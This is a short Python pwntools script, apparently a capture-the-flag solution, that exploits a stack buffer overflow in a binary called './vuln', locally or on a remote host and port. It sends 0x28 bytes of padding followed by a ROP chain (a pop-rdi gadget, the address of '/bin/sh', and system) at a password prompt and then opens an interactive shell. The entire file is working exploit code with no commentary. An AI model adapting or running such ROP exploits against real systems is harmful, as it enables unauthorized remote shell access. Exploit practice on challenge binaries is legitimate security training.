from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./vuln"
exe = ELF(_path)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

_pop_rdi = 0x4012bb
_bin_sh = 0x404048
_system = 0x401257
def main():
    payload = b'a' * 0x28 + p(_pop_rdi) + p(_bin_sh) + p(_system)
    chall.sendlineafter(b'password: ', payload)
    chall.interactive()

if __name__ == "__main__":
    main()
